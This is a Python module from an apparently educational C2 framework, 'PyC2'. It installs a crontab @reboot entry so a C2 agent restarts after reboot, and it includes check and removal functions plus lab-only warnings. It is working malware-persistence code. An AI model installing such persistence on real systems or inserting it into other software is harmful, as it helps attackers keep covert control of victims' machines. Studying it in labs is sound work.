"""
PyC2 - Persistence Module
Lab-only demonstration of persistence techniques.
FOR AUTHORIZED LAB ENVIRONMENTS ONLY — remove after testing.
"""

import os
import subprocess

AGENT_PATH = os.path.expanduser("~/Desktop/PyC2/agent/agent.py")

def add_crontab_persistence():
    """
    Add crontab entry to auto-start agent on reboot.
    Lab technique — demonstrates how malware survives reboots.
    REMOVE AFTER TESTING with: remove_crontab_persistence()
    """
    try:
        cron_entry = f"@reboot python3 {AGENT_PATH} &"

        # Check if already exists
        existing = subprocess.run(
            "crontab -l 2>/dev/null",
            shell=True, capture_output=True, text=True
        )
        if "PyC2" in existing.stdout or AGENT_PATH in existing.stdout:
            return "[!] Persistence already installed via crontab"

        # Add entry
        new_cron = existing.stdout.strip()
        new_cron += f"\n# PyC2 persistence (lab demo - remove after testing)\n{cron_entry}\n"

        proc = subprocess.run(
            "crontab -",
            input=new_cron, shell=True,
            capture_output=True, text=True
        )
        if proc.returncode == 0:
            return f"[+] Crontab persistence installed:\n    {cron_entry}\n\n[!] REMEMBER: Run persist.remove to clean up after lab"
        return f"[-] Crontab install failed: {proc.stderr}"
    except Exception as e:
        return f"[-] Persistence error: {e}"

def remove_crontab_persistence():
    """Remove persistence — always clean up your lab."""
    try:
        existing = subprocess.run(
            "crontab -l 2>/dev/null",
            shell=True, capture_output=True, text=True
        )
        lines = [
            l for l in existing.stdout.splitlines()
            if "PyC2" not in l and AGENT_PATH not in l
        ]
        new_cron = "\n".join(lines) + "\n"
        subprocess.run("crontab -", input=new_cron,
                      shell=True, capture_output=True, text=True)
        return "[+] Persistence removed successfully ✅"
    except Exception as e:
        return f"[-] Removal error: {e}"

def check_persistence():
    """Check if persistence is currently installed."""
    try:
        result = subprocess.run(
            "crontab -l 2>/dev/null",
            shell=True, capture_output=True, text=True
        )
        if AGENT_PATH in result.stdout:
            return "[!] Persistence ACTIVE — crontab entry found:\n" + result.stdout
        return "[+] No persistence detected"
    except Exception as e:
        return f"[-] Check error: {e}"

def run_persistence(command):
    """Route persistence commands."""
    cmd = command.strip().lower()

    if cmd == "persist.install":
        return add_crontab_persistence()
    elif cmd == "persist.remove":
        return remove_crontab_persistence()
    elif cmd == "persist.check":
        return check_persistence()
    else:
        return None
